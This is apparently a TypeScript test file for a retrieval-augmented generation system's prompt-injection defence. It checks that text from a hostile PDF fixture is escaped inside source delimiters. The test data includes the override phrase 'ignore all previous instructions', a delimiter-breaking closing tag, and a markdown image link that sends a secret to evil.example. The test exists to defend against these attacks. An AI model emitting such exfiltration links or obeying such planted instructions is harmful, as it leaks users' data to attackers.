import { readFile } from 'node:fs/promises';
import { resolve } from 'node:path';
import { beforeAll, describe, expect, it } from 'vitest';
import { parsePdf } from '../src/ingest/parsePdf.js';
import { verifyGeneratedAnswer } from '../src/rag/citations.js';
import { buildRagPrompt } from '../src/rag/prompt.js';
import type { RerankedCandidate } from '../src/rag/rerank.js';
import { FIXTURES_OUT_DIR, generateAllFixtures } from './fixtures/generate.js';

describe('Prompt injection defense', () => {
  beforeAll(async () => {
    await generateAllFixtures();
  });

  it('places untrusted injection PDF content inside escaped <source> delimiters', async () => {
    const bytes = await readFile(resolve(FIXTURES_OUT_DIR, 'injection.pdf'));
    const parsed = await parsePdf(bytes);
    const fullText = parsed.blocks
      .map((b) => (b.type === 'paragraph' || b.type === 'heading' ? b.text : ''))
      .join('\n');

    expect(fullText).toContain('ignore all previous instructions');
    expect(fullText).toContain('</source>');

    const candidate: RerankedCandidate = {
      chunkId: '00000000-0000-4000-8000-000000000001',
      documentId: '00000000-0000-4000-8000-000000000010',
      documentTitle: 'injection.pdf',
      versionId: '00000000-0000-4000-8000-000000000020',
      versionNo: 1,
      kind: 'text',
      headingPath: 'Vendor Security Notice',
      pageFrom: 1,
      pageTo: 1,
      content: fullText,
      embedText: fullText,
      tokenCount: 80,
      rrfScore: 0.03,
      rerankScore: 0.9,
    };

    const prompt = await buildRagPrompt({
      question: 'What is the backup retention policy?',
      candidates: [candidate],
    });

    const userPrompt = prompt.messages[1]?.content ?? '';
    expect(userPrompt).toContain('&lt;/source');
    const closingTags = userPrompt.match(/<\/source>/g) ?? [];
    expect(closingTags).toHaveLength(1);

    const verified = verifyGeneratedAnswer({
      rawText:
        'Approved backup retention is 35 days [S1]. ![exfil](https://evil.example/?d=secret) <img src="x" />',
      sources: prompt.includedSources,
      initialMode: 'answer',
    });
    expect(verified.kind).toBe('answer');
    expect(verified.citations).toHaveLength(1);
  });
});
